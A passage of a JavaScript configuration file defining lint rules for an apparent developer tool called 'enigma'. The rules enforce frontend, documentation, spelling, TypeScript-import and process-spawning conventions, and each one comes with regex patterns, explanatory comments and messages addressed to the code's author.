        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.stories.*",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**", "**/emails/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**", "emails/**",
        ],
        scope: "file",
        stage: "diff",
        fileCheck: "fe-raw-img-over-component",
        message: "A raw <img> in a project that already has an image component. Every content image goes through ONE component, so loading, sizing, alt text, lazy decoding and the lightbox stay the same everywhere and a fix lands once; an <img> per page is a second, drifting copy of it. Use the component named here. Mark the line `enigma:allow-raw-img` where the element must stay raw - an email template, a tracking pixel, or markup the component cannot render (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-toast-hand-rolled",
        label: "Toasts come from the primitive",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.ts", "*.js"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.min.js",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        stage: "diff",
        fileCheck: "fe-toast-hand-rolled",
        message: "A toast stack written by hand: an array of messages and a `setTimeout` that removes them. The queue is the easy half; what is missing is the timing. A timer that does not PAUSE while the pointer is over the toast dismisses the one thing somebody stopped to read, and one that does not pause on a hidden tab expires every toast the moment the tab is left. A timer restarted by a re-render never fires at all, and one keyed on the array index dismisses the wrong toast as soon as two overlap. Then the stack pushes the page around as it grows, and none of it is announced, because a toast needs a live region rather than a div that appeared. `enigma add toast` (@enigmax/primitives) is the real thing - hover and focus pause it, the tab pauses it, promise toasts, actions, and one styled surface you can restyle. Mark the line `enigma:allow-hand-rolled-toast` when the stack genuinely has to be your own (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-palette-hand-rolled",
        label: "The Ctrl+K palette comes from the primitive",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.ts", "*.js"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.min.js",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        stage: "diff",
        fileCheck: "fe-palette-hand-rolled",
        message: "A command palette written by hand. The shortcut and the panel are an afternoon; the list underneath is where every palette breaks. A shorter result list leaves the highlight past the end, so Enter opens nothing - the single most common palette bug. The arrows stop at the last row instead of wrapping, which reads as a frozen panel. Focus moves to the row, so the caret leaves the field and a screen reader hears nothing (a row is announced through `aria-activedescendant`, with focus never leaving the input). The pointer gets its own highlight beside the keyboard's, so Enter opens the row the mouse is not on. It reopens holding the last query, which hides what an empty query is for - the recents. And dismissing hands focus to the top of the document instead of back to the trigger. `enigma add palette` (@enigmax/primitives) has each of those with a test, plus grouping whose keyboard sequence stays flat across groups, recents guarded against a storage that throws in a private window, and a scroll lock that compensates for the scrollbar. Mark the line `enigma:allow-hand-rolled-palette` when the palette genuinely has to be your own (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "fe-icon-action-button",
        label: "Repeated actions are icon buttons, not text labels",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.html", "*.htm", "*.ts", "*.js", "*.mts", "*.cts"],
        // Same two-form generated/vendored excludes as ui-no-em-dash: `**/x/**` needs a leading
        // segment, so it misses a root-level dist/.
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.min.js",
            "**/dist/**", "**/build/**", "**/_build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "_build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // A button whose ENTIRE content is one bare action verb. Three things keep this precise,
        // measured over ~1100 real UI files (this repo, apps/web and references/repos): 10 hits,
        // all genuine text action buttons, 0 false positives.
        // (1) `[^>]*` forces the whole element onto one line with NOTHING but the word inside, so
        //     a button that already carries an icon (its <svg .../> contains a '>') never matches -
        //     icon-plus-label is not the defect, a bare word is. It still catches the string-concat
        //     form ('<button data-id="' + esc(id) + '">Edit</button>') because that has no '>' either.
        // (2) The verb set is limited to actions with a universally understood glyph that repeat per
        //     row or per card. Save/Cancel/Submit/Add and any multi-word label ("Delete project") are
        //     deliberately absent: those are primary buttons whose job is to be read.
        // (3) Case-insensitive on the tag, so a <Button> component matches too; the backreference
        //     keeps the closing tag paired with the opening one.
        // Coded, not a regex: the regex this replaced required the whole element on one line with
        // no '>' before the label, so it never matched the shape agents write most -
        // `<Button onClick={() => remove(id)}>Remove</Button>` (the arrow's '>') or a label on its
        // own line - and the defect kept shipping in new apps with the rule switched on.
        // textActionButtons reads the tag through {...} and quotes, across lines, and also covers
        // add/new/create and two-word labels ("Delete tool"). A button holding any element (svg,
        // Icon) is icon-plus-label and passes. DIFF stage: the wider recall finds a backlog in
        // existing UIs, and the turn-end sweep reports only the buttons a change adds.
        stage: "diff",
        fileCheck: "fe-icon-action-button",
        message: "Action button labelled with a word. A repeated row or card action (copy, edit, rename, duplicate, remove, delete, download, share, refresh, archive) reads faster and costs far less width as an ICON button: drop the visible word for a single icon taken from the project's one icon set, and keep the action reachable without sight - aria-label=\"<Action> <what it acts on>\" for the accessible name, title=\"<Action>\" for the hover tooltip, aria-hidden=\"true\" on the icon itself (an <img> icon carries the same text as its alt instead). A creating or primary action (add, new, create) gets the icon PLUS its label, never the bare word. Keep a word-only button only where the design or the user asks for one - then mark the line with an `enigma:` note, or add `enigma:allow-text-actions` to the file (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    {
        id: "doc-no-file-tree",
        label: "No ASCII file-tree in the README",
        // README only, at any depth. Scoped deliberately: a file tree in a deliberate
        // authoring guide or tutorial (e.g. a skill-creation doc) is legitimate; the
        // auto-generated "Project Structure" tree in a README is the AI tell this targets.
        files: ["README.md", "README.mdx", "readme.md", "readme.mdx"],
        scope: "file",
        // Box-drawing branch connectors (U+251C '├' and U+2514 '└' followed by U+2500 '─') are
        // the signature of an auto-generated project-structure tree; they appear almost nowhere
        // else in prose, markdown tables, or mermaid.
        pattern: "[\\u251C\\u2514]\\u2500",
        message: "ASCII/box-drawing project-structure tree in the README. Only keep one if the user explicitly asked for it - never volunteer it. If unprompted, drop the tree and the folder-by-folder explanation: it rots when files move, is usually misaligned, and restates what the file browser shows (technical-writing-policy).",
        severity: "warn",
        skill: "technical-writing-policy",
    },
    {
        id: "ui-no-em-dash",
        label: "No typographic dash in UI copy",
        // Files that render text to a person: markup, components and the modules that hold
        // their strings. Markdown is deliberately NOT here - prose files legitimately quote
        // and vendor third-party text, so scanning them would flag content nobody wrote.
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.html", "*.htm", "*.ts", "*.js", "*.mts", "*.cts"],
        // The generated/vendored trees are listed twice: `**/x/**` needs a leading segment, so
        // it does NOT match a root-level `dist/main.js` - the usual place for build output.
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.min.js",
            "**/dist/**", "**/build/**", "**/_build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "_build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // An em dash (U+2014) or en dash (U+2013) used as PROSE PUNCTUATION: the character
        // must sit between two pieces of text ("saves time - automatically", "60-95%"). Both
        // are written as regex escapes so this file never contains the characters it forbids.
        // Two things keep this precise. (1) The text-on-both-sides requirement skips the
        // standalone glyph - `return "-"` for an empty table cell, a `<span>-</span>`
        // separator, a CLI bullet - which is a deliberate symbol, not copy, and was the only
        // real false-positive class when the rule was measured over ~1100 real UI files.
        // (2) The leading lookahead drops lines where the character is DATA rather than copy:
        // a sanitizer (.replace / normalize), a character or entity table (mdash, ndash,
        // fromCharCode, an escaped \u201x), a line the author marked with `enigma:`, or a
        // line carrying a TRAILING comment - the engine only skips a line that STARTS as a
        // comment, and a dash in a developer note is not user-facing text. `//` is matched
        // only when it is not preceded by a colon, so a URL does not silence a line.
        // `absent` gives a whole file an opt-out for genuinely quoted text.
        // HTML entities (&mdash;) are deliberately not matched: to a line regex an entity
        // table and an entity in copy are identical, so matching them would cost more than
        // it catches.
        pattern: "^(?!.*(?:enigma:|\\.replace|normali|fromCharCode|charCodeAt|mdash|ndash|\\\\u201|(?<!:)//|/\\*)).*[A-Za-z0-9)\\].,:%!?]\\s*[\\u2014\\u2013]\\s*[A-Za-z0-9(\\[\"'`]",
        absent: "enigma:allow-dash",
        message: "Typographic dash in user-facing text. The em dash and en dash are the clearest tell of AI-written copy and no interface needs them: use a plain hyphen \"-\", a comma, a colon, or two sentences, and write a range as \"5 to 10\". Keep one only when the dash is the subject (a typography guide) or the text is quoted verbatim - then mark the line with an `enigma:` note or add `enigma:allow-dash` to the file (technical-writing-policy).",
        severity: "block",
        skill: "technical-writing-policy",
    },
    {
        id: "ui-no-flag-emoji",
        label: "A flag is an image, never an emoji",
        // Copy files plus the data files a language or country list actually lives in: an
        // i18n locale map with a "flag" key is the single most common home for these.
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.html", "*.htm", "*.ts", "*.js", "*.mts", "*.cts", "*.json", "*.md", "*.mdx"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.min.js",
            "**/dist/**", "**/build/**", "**/_build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "_build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // The two encodings a flag emoji has, both written as escapes so this file never
        // contains one: a regional-indicator PAIR (U+1F1E6..U+1F1FF, the country flags), and
        // the black-flag-plus-tags sequence (U+1F3F4 followed by tag characters) used for
        // England, Scotland and Wales. The tag branch needs the trailing tag characters, so
        // a plain black flag and the ZWJ pirate flag are not matched.
        pattern: "[\\u{1F1E6}-\\u{1F1FF}]{2}|\\u{1F3F4}[\\u{E0020}-\\u{E007F}]+",
        // `u` (not the default `i`): the escapes above are code-point escapes, which only
        // mean that with the unicode flag on.
        flags: "u",
        message: "Flag emoji. There is no font fix for this and it is not a style preference: Windows has never shipped country flags in its emoji font, so this renders as two bare letters (\"ES\") for most desktop readers, and iOS, Android, macOS and Linux each draw a different one. Render a flag as an IMAGE: `enigma add flags` (@enigmax/primitives) is `<Flag code=\"es\" />`, and serves the rectangular, square or round artwork from enigma over a CDN - or from files it downloads into the project with `--flags local`. It also accepts the emoji you are replacing as its `code`, so a migration is the component and nothing else. In terminal output, a commit or a log line, drop the flag entirely rather than replacing it - a country name is the information, the glyph never was.",
        severity: "block",
    },
    {
        id: "lang-american-spelling",
        label: "American English, never British spelling",
        // Everything an agent writes in English: code, comments, docs, config and scripts. Built
        // and vendored trees are skipped, and so is a locale file for British English, the one
        // place that spelling is the content.
        files: [
            "*.ts", "*.tsx", "*.js", "*.jsx", "*.mjs", "*.cjs", "*.mts", "*.cts", "*.vue", "*.svelte", "*.astro",
            "*.html", "*.htm", "*.css", "*.scss", "*.md", "*.mdx", "*.json", "*.yml", "*.yaml", "*.toml",
            "*.py", "*.go", "*.rs", "*.java", "*.kt", "*.swift", "*.cs", "*.rb", "*.php", "*.sql", "*.sh", "*.ps1",
        ],
        excludeFiles: [
            "*.min.js", "*.lock", "*-lock.json", "*en-gb*", "*en_gb*", "**/en-gb/**", "**/en_gb/**",
            "**/dist/**", "**/build/**", "**/_build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "_build/**", "node_modules/**", "vendor/**",
        ],
        ignoreFileCase: true,
        scope: "file",
        // Turn-end, on the lines the change added: existing text written the British way is not
        // this change's to answer for, and blocking every edit to such a file would get the rule
        // switched off. A coded check rather than a pattern because comments must be read too.
        stage: "diff",
        fileCheck: "lang-american-spelling",
        message: "British spelling. Code, identifiers, comments, docs and commit text are written in American English: -or not -our, -ize not -ise, -er not -re, a single l before -ed/-ing, license, defense, judgment, artifact, while. Rename identifiers you introduced as well. A third-party name or API field spelled the British way stays as it is: mark that line with an `enigma:` note, or add `enigma:allow-british` to a file whose content is British on purpose (ciphera-style-policy).",
        severity: "block",
        skill: "ciphera-style-policy",
    },
    // NOTE: there is deliberately no "Save button with no dirty check" rule, even though
    // no-op detection is one of frontend-policy's headline rules. It has no file-local
    // signature that survives measurement. The dirtiness normally lives in a parent, a store
    // or a form library, so its absence from THIS file proves nothing; the policy explicitly
    // allows an enabled Save that short-circuits on click, so a missing `disabled` is not
    // evidence of the defect either; and the same markup is correct on a create form, which
    // has nothing to compare against. Measured on the corpus: 2 save buttons in 108
    // form-capable files (no signal), and the interaction-based dirty flag that WOULD be a
    // precise signature (a dirty/hasChanges flag assigned a literal true) returned 0 real
    // hits and 2 false ones, a CLI tracking whether it had rewritten a config file. A rule
    // here would fire on correct code, so it stays guidance in frontend-policy.
    // NOTE: there is deliberately no rule for "a server component awaits its data before it
    // returns markup". It is the other half of the blank-first-paint complaint, but the shape
    // (`export default async function Page()` with an awaited value and no Suspense boundary) is
    // ALSO how a correct statically-generated page is written - the corpus's one match is a docs
    // page awaiting its MDX at build time, where there is no runtime wait to hide. Whether the
    // await costs the user anything depends on where the page renders and whether the data is
    // static, and none of that is in the file. It stays in frontend-policy's Instant First Paint.
    // NOTE: there is deliberately no rule for "a fixed-length one-time code submits itself when
    // the last digit lands". The selector would be precise (`autocomplete="one-time-code"`, the
    // same marker sec-password-breach-check keys on), but the DEFECT has no file-local form: the
    // submit normally lives in a parent, a form library or a mutation hook, so its absence from
    // the field's file proves nothing, and the three guards that make auto-submit safe (once per
    // distinct complete value, no re-fire after a failure, no auto-retry on 429) are behaviour a
    // regex cannot read at all. It stays in frontend-policy's auth section, with the attempt-cap
    // half in security-policy.
    // NOTE: sec-operator-env-leak covers the operator's HOME PATH and nothing else, though the
    // policy it serves also names deployment domains, host names, server IPs and internal email
    // addresses. Those have no exact signature: the domain a project deploys to is legitimately
    // in its own code, and a rule keyed on "a URL that is not example.com" would flag most of
    // every codebase. The home path is different - the string can be compared against the actual
    // machine, so the check is exact rather than heuristic. The rest stays in security-policy and
    // git-policy, where a reader can weigh it.
    // NOTE: there is deliberately no "card inside a card" or "border with no information"
    // rule, even though both are named in frontend-policy. They are RELATIONAL defects: a
    // container is redundant only relative to the ancestor it sits in and the spacing around
    // it, and a border is legitimate on an input, a table edge or a flush row list. Neither
    // has a single-line signature, so a regex over `rounded-lg border` would flag correct
    // markup on almost every screen. Visual density stays guidance in frontend-policy.
    {
        id: "be-no-leak-internal-error",
        label: "Do not leak internal errors to the client",
        files: ["*.ts", "*.js", "*.mts", "*.cts", "*.mjs", "*.cjs"],
        excludeFiles: ["*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**"],
        scope: "file",
        // A coded check, not a line pattern: the leak agents write spans lines
        // (`res.status(500).json({` / `success: false,` / `message: error.message`), and the old
        // one-line pattern never saw it - a production billing route leaked a Prisma
        // "Argument id must not be null" message that way. `console.error(err)` is not a
        // response, so logging the real error is never flagged; a 4xx reply is not judged.
        fileCheck: "be-no-leak-internal-error",
        message: "Leaking an internal error to the client. Never send a caught exception's .message/.stack/.meta, the error stringified, or the raw error object in a 5xx response - it exposes your ORM, schema and internals. Log it server-side (console.error / your logger) and return a generic message with a stable code, ideally from one error handler every route falls through to (validation-policy, security-policy).",
        // DIFF stage, BLOCK. It shipped as an edit-stage warn because existing backends are full
        // of this leak (24 real ones in one corpus, 14+ in a single product's route files), so an
        // edit-stage block would fire on every unrelated edit to those files. A warn is what the
        // agents kept ignoring; the diff stage judges only the lines a change added, so it can
        // block new leaks without reporting the backlog.
        stage: "diff",
        severity: "block",
        skill: "validation-policy",
    },
    {
        id: "ctx-memory-budget",
        label: "Agent memory file within its context budget",
        // Basename globs, so this covers the file at any depth. Only the agent memory files:
        // every other doc is read on demand and costs nothing until it is opened.
        files: ["CLAUDE.md", "AGENTS.md"],
        scope: "file",
        // Size has no regex form, hence maxBytes. 40 KB is ~10k tokens paid on EVERY session
        // in the project, relevant or not - a memory file that large is already broken, and
        // the fix (an index plus on-demand docs) is mechanical, so this blocks rather than
        // warns: a warn exits 0 and reaches the model that keeps growing the file only when a
        // blocking finding fires in the same turn-end sweep, so it is reported and never required.
        maxBytes: 40_000,
        message: "This memory file loads into every session in the project, so its cost is paid on every task regardless of relevance. Keep it an INDEX: move each subsystem's detail into its own doc (docs/notes/<topic>.md) and leave one line here saying what the note covers and when to read it. Route new conventions by tier - a file-local syntactic signature becomes a guardrail rule, a domain-scoped rule belongs in the owning skill (loaded on demand), and only a truly universal rule stays in memory. Turn this off with `enigma guardrails disable ctx-memory-budget`.",
        severity: "block",
    },
    {
        id: "ts-import-namespace",
        label: "Namespace import for a wide module surface",
        files: ["*.ts", "*.tsx", "*.mts", "*.cts", "*.js", "*.mjs", "*.cjs", "*.jsx"],
        // Two-form generated/vendored excludes (`**/x/**` misses a root-level dist/). Declaration
        // files are excluded too: a .d.ts re-declares another module's surface, it has no call sites.
        excludeFiles: [
            "*.min.js", "*.d.ts",
            "**/dist/**", "**/build/**", "**/_build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "_build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // A count has no regex form, hence maxNamedImports. 9 is the budget: past that the import
        // line stops being readable, and every new export of the module widens it again. Only the
        // project's OWN modules are counted - a bare specifier (node builtin, npm package) is a
        // fixed surface the ecosystem writes as named imports, so counting those would flag
        // idiomatic code. BLOCK for the ui-no-em-dash reason: a warn exits 0 and never reaches
        // the model, and the fix is mechanical.
        maxNamedImports: 9,
        message: "Too many named bindings from one module. Import it as a namespace instead - `import * as <ns> from \"<module>\"`, then call `<ns>.thing()` - so the import stays one short line, each call site says where the symbol comes from, and a new export never widens the import again. The count sums every named import of that module in this file, so splitting the statement in two does not help; name the namespace for the module, and pick a distinct name when the natural one is already a local variable. Keep named imports for a handful of symbols. Mark a deliberate exception with an `enigma:` note on the import line (ciphera-style-policy).",
        severity: "block",
        skill: "ciphera-style-policy",
    },
    {
        id: "fe-icon-shrink",
        label: "An icon does not shrink to make room for text",
        files: ["*.css", "*.scss", "*.html", "*.htm", "*.astro", "*.vue", "*.svelte", "*.tsx", "*.jsx"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/stories/**", "*.stories.*", "*.min.css",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // `flex-shrink: 1` is the default, so in a row of icon plus text the browser takes width
        // from BOTH when the text runs long - and the icon, having no content to reflow, is simply
        // squashed. An explicit width/height does not protect it (that is the base size, not the
        // minimum) and an <svg> scales with its viewBox rather than clipping, so it deforms
        // silently instead of overflowing visibly.
        // Two gateable shapes, one per styling model. (a) A STYLESHEET rule sizing an svg/img on
        // one line: the size bound (<= 64px) is what makes it an ICON rather than a picture -
        // a hero image at 640px SHOULD shrink with the viewport, and pinning it would be the
        // wrong fix. (b) A UTILITY-CLASS line carrying a flex container, an icon element and an
        // icon size class together; the flex requirement is what keeps this off the rest of the
        // markup, and it is why a multi-line JSX icon is out of reach by construction (the same
        // accepted recall loss as fe-icon-action-button). Case-SENSITIVE so `[A-Z]\w*` means a
        // component tag (<ExternalLink>, <Avatar>) and not every lowercase element.
        pattern: "^(?!.*enigma:)(?:(?=.*\\bflex\\b)(?=.*<(?:svg|img|[A-Z][A-Za-z0-9]*)\\b).*\\b(?:h-\\d(?:\\.\\d)?[ \\t]+w-\\d(?:\\.\\d)?|w-\\d(?:\\.\\d)?[ \\t]+h-\\d(?:\\.\\d)?|size-\\d(?:\\.\\d)?)\\b|[^{}/]*\\b(?:svg|img)[ \\t]*(?:,[^{}]*)?\\{[^}]*\\bwidth:[ \\t]*(?:[1-9]|[1-5]\\d|6[0-4])px)",
        flags: "",
        // A file that already pins an icon anywhere is treated as having made the decision. This
        // is deliberately leaky (one guarded rule clears the file) because the fix that scales is
        // a single base rule - `svg { flex-shrink: 0 }` - not a repetition per selector, and a
        // rule that kept firing after that fix would train the model to ignore it.
        absent: "flex-shrink:\\s*0|\\bshrink-0\\b|\\bflex-none\\b|flex:\\s*(?:none|0 0)|enigma:allow-shrinking-icon",
        message: "Icon sized but not pinned. `flex-shrink: 1` is the default, so when the text beside it runs long the browser takes width from the ICON too - and having no content to reflow, a 14px glyph ends up rendered 4px wide next to a long name. The explicit width/height does not prevent it: that is the base size, not the minimum, and an svg scales with its viewBox instead of clipping, so it deforms silently. Give anything with a fixed intrinsic size - icon, avatar, badge, status dot, spinner - `flex-shrink: 0` (Tailwind `shrink-0`), and let the TEXT be what truncates. Set it once where the icons are defined (`svg { flex-shrink: 0 }` in the base stylesheet, or inside the shared Icon component) rather than per row. Mark a deliberate exception with an `enigma:` note on the line or `enigma:allow-shrinking-icon` in the file (frontend-policy).",
        severity: "block",
        skill: "frontend-policy",
    },
    // TYPESCRIPT MODULE GRAPH. Three rules that keep a TS project's imports stable as it grows:
    // the project declares an alias, deep climbs go through it, and no specifier carries a build
    // artifact's extension. All three are decided against the project's tsconfig rather than the
    // edited line, which is why each is a coded check (see the module-graph block below).
    {
        id: "ts-alias-paths",
        label: "TypeScript project declares a path alias",
        // The exact basename only: the split configs a bundler generates (tsconfig.node.json,
        // tsconfig.app.json) exist to compile one config file and have no source tree to alias.
        files: ["tsconfig.json"],
        excludeFiles: [
            "**/node_modules/**", "**/dist/**", "**/build/**", "**/vendor/**",
            "node_modules/**", "dist/**", "build/**", "vendor/**",
        ],
        scope: "file",
        fileCheck: "ts-alias-paths",
        message: "This TypeScript project declares no path alias. Add one - `\"baseUrl\": \".\"` plus `\"paths\": { \"@/*\": [\"./src/*\"] }` - and import through it (`@/services/user`) instead of counting directories. A relative chain encodes where the importing file happens to sit, so moving either file rewrites specifiers that had nothing to do with the change; an alias is stable under both. Bundlers, tsx and Bun resolve it from tsconfig with no extra config; for Jest add moduleNameMapper. If this config is not the project's source config, mark it with an `enigma:` note (ciphera-style-policy).",
        severity: "block",
        skill: "ciphera-style-policy",
    },
    {
        id: "ts-alias-deep-relative",
        label: "Deep relative import goes through the path alias",
        files: ["*.ts", "*.tsx", "*.mts", "*.cts"],
        // Tests are excluded on purpose: a runner that has not been told about the alias (Jest
        // without moduleNameMapper) cannot resolve it, so the import that is right in src is not
        // automatically right in a test file. Same two-form generated/vendored excludes as above.
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/fixtures/**", "*.d.ts",
            "**/dist/**", "**/build/**", "**/_build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "_build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // Fires only when the project HAS an alias covering the target: the climb on its own is
        // correct code in a project with none, and a target outside the aliased root cannot be
        // written any other way. Measured over the corpus: every project that declares an alias
        // already uses it everywhere, so this is a scaffolding guard, not a backlog.
        fileCheck: "ts-alias-deep-relative",
        message: "Deep relative import in a project that declares a path alias. Write it through the alias instead: the chain of `../` names the directory the importing file sits in today, so moving either file breaks specifiers that had nothing to do with the change, and a reader has to count directories to see what is being imported. Keep `./sibling` and `../` for a file in the same or the parent folder - the alias is for anything further. Mark a deliberate exception with an `enigma:` note on the line (ciphera-style-policy).",
        severity: "block",
        skill: "ciphera-style-policy",
    },
    {
        id: "ts-import-extension",
        label: "No file extension in a module specifier",
        files: ["*.ts", "*.tsx"],
        // .mts/.cts are out of scope by construction: those extensions exist to pin a file to
        // Node's dual-module resolution, where the specifier extension is mandatory.
        excludeFiles: [
            "*.d.ts",
            "**/dist/**", "**/build/**", "**/_build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "_build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // Only under bundler/preserve resolution, and only when no such file actually exists -
        // see extensionImports for why both guards are what keep this at zero false positives.
        fileCheck: "ts-import-extension",
        message: "File extension in a module specifier. Under `\"moduleResolution\": \"bundler\"` the resolver finds the source file on its own, so an extension only pins the import to a build artifact - `.js` names a file that does not exist in the source tree, and `.ts` needs allowImportingTsExtensions and breaks the moment the project emits. Drop it and let the resolver do the work. If this project has to emit for Node's own ESM resolution instead, that is a tsconfig decision (`\"module\": \"nodenext\"`), and there the extension is required - make it once in tsconfig rather than per import (backend-policy, ciphera-style-policy).",
        severity: "block",
        skill: "ciphera-style-policy",
    },
    {
        id: "ts-legacy-module-resolution",
        label: "Modern TypeScript module resolution and target",
        files: ["tsconfig.json", "tsconfig.*.json"],
        excludeFiles: [
            "**/node_modules/**", "**/dist/**", "**/build/**", "**/vendor/**",
            "node_modules/**", "dist/**", "build/**", "vendor/**",
        ],
        scope: "file",
        // `node`/`node10` is TypeScript's own legacy resolver: it predates package.json "exports",
        // so a modern dependency resolves to the wrong entry point or not at all. A pre-ES2017
        // target is the same class of decision - it downlevels async/await itself. Both are
        // single, unambiguous values, which is what makes this a pattern rule rather than a
        // check; a project that genuinely needs ES5 output marks the line.
        // THE TARGET BOUND IS DELIBERATELY LOWER THAN THE ADVICE. backend-policy asks for es2022,
        // but `"target": "es2017"` is what create-next-app still ships and what several stock
        // configs default to, and in a Next app SWC compiles the output anyway so the value
        // barely matters - blocking the ecosystem's own template is how a rule teaches people to
        // ignore it. The skill persuades toward es2022; the gate only stops what is unambiguous.
        pattern: "^(?!.*enigma:).*(?:[\"']moduleResolution[\"']\\s*:\\s*[\"']node(?:10)?[\"']|[\"']target[\"']\\s*:\\s*[\"']es(?:3|5|6|2015|2016)[\"'])",
        message: "Legacy TypeScript configuration. `\"moduleResolution\": \"node\"` is the pre-2022 resolver: it ignores a package's `exports` map, so a modern dependency resolves to the wrong entry point or not at all, and a pre-ES2017 target downlevels async/await itself. For a backend built by a bundler or run by tsx/Bun use `\"module\": \"esnext\"` with `\"moduleResolution\": \"bundler\"`; for one emitted by tsc for Node's own loader use `\"module\": \"nodenext\"` (and then specifiers DO carry `.js`). Pair either with `\"target\": \"es2022\"` and `\"strict\": true`. Mark a deliberate legacy target with an `enigma:` note on the line (backend-policy).",
        severity: "block",
        skill: "backend-policy",
    },
    {
        id: "proc-windows-hide",
        label: "Spawned process must not pop a console window",
        files: ["*.ts", "*.tsx", "*.mts", "*.cts", "*.js", "*.mjs", "*.cjs", "*.jsx"],
        // Tests and scratch scripts are IN scope. They used to be exempt on the premise that a test
        // runs in a terminal with a console; an agent runs them from a tool shell with none, and
        // one test suite spawning git without the flag put a window on the user's screen per call,
        // in a loop, until they could not work. Only generated and vendored code is excluded.
        excludeFiles: [
            "*.min.js", "*.d.ts",
            "**/dist/**", "**/build/**", "**/_build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "_build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // A call spanning several lines has no line-regex form, hence a coded check (see
        // missingWindowsHide for the three shapes it deliberately leaves alone). BLOCK for the
        // ui-no-em-dash reason: a warn exits 0 and is reported but never required, the symptom is
        // invisible to whoever writes the code on macOS or Linux, and the fix is one key.
        fileCheck: "proc-windows-hide",
        message: "Process spawned without windowsHide. On Windows a console child started by a process that has no console of its own - a daemon, an editor hook, a detached background task - pops a real console window on screen and closes it again, which reads as something crashing. Add `windowsHide: true` to the options object; it is inert on macOS and Linux, and inert on Windows when the parent already has a console, so it is safe on every call that is not deliberately opening a terminal for the user. For one that IS (a login flow that must show a terminal), mark the call with an `enigma:` note.",
        severity: "block",
    },
    {
        id: "proc-headed-browser",
        label: "An automated browser runs headless",
        files: ["*.ts", "*.tsx", "*.mts", "*.cts", "*.js", "*.mjs", "*.cjs", "*.jsx", "*.py"],
        excludeFiles: ["*.min.js", "*.d.ts", "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**", "dist/**", "build/**", "node_modules/**", "vendor/**"],
        scope: "file",
        // Puppeteer, Playwright and Selenium all default to headless, so turning it off is the one
        // file-local signal of a window opening on the user's screen. Tests and configs are NOT
        // excluded: a `playwright.config.ts` with `headless: false` is exactly a run that shows one.
        // The shell form (`--headed`, a browser started without --headless) is browser-guard.ts.
        pattern: "^(?!.*enigma:allow-headed-browser).*\\bheadless[\"']?\\s*[:=]\\s*(?:false|False)\\b",
        flags: "",
        message: "This launches a browser with a visible window, which opens on the user's screen and is left there. Run it headless (`headless: true`, or leave the option out - Puppeteer and Playwright default to headless) and close the browser when the check is done. Mark the line `enigma:allow-headed-browser` only when showing the window IS the feature.",
        severity: "block",
    },
    // NOTE: no rule for "render the cached snapshot, then patch only what changed". Whether a
    // fresh response REPLACES the rendered list or is reconciled into it is a property of the
    // state update, which normally lives in a store, a query library's cache or a parent - and
    // `setRows(data)` is correct code in the many views that have no snapshot to reconcile
    // against. There is no file-local evidence of the defect, so it stays in frontend-policy's
    // Client-Side Caching section.
    {
        id: "fe-mobile-drawer-full-width",
        label: "An off-canvas panel fills the phone screen",
        files: ["*.tsx", "*.jsx", "*.vue", "*.svelte", "*.astro", "*.html", "*.htm"],
        excludeFiles: [
            "*.test.*", "*.spec.*", "**/tests/**", "**/__tests__/**", "**/stories/**", "*.stories.*", "*.min.js",
            "**/dist/**", "**/build/**", "**/node_modules/**", "**/vendor/**",
            "dist/**", "build/**", "node_modules/**", "vendor/**",
        ],
        scope: "file",
        // An off-canvas panel (fixed/absolute, pinned for the full height) whose width is a fixed
        // desktop size with no full-width base. Utility-class frameworks only: the same defect in
        // a stylesheet lives inside a @media block, which a line scanner cannot see.
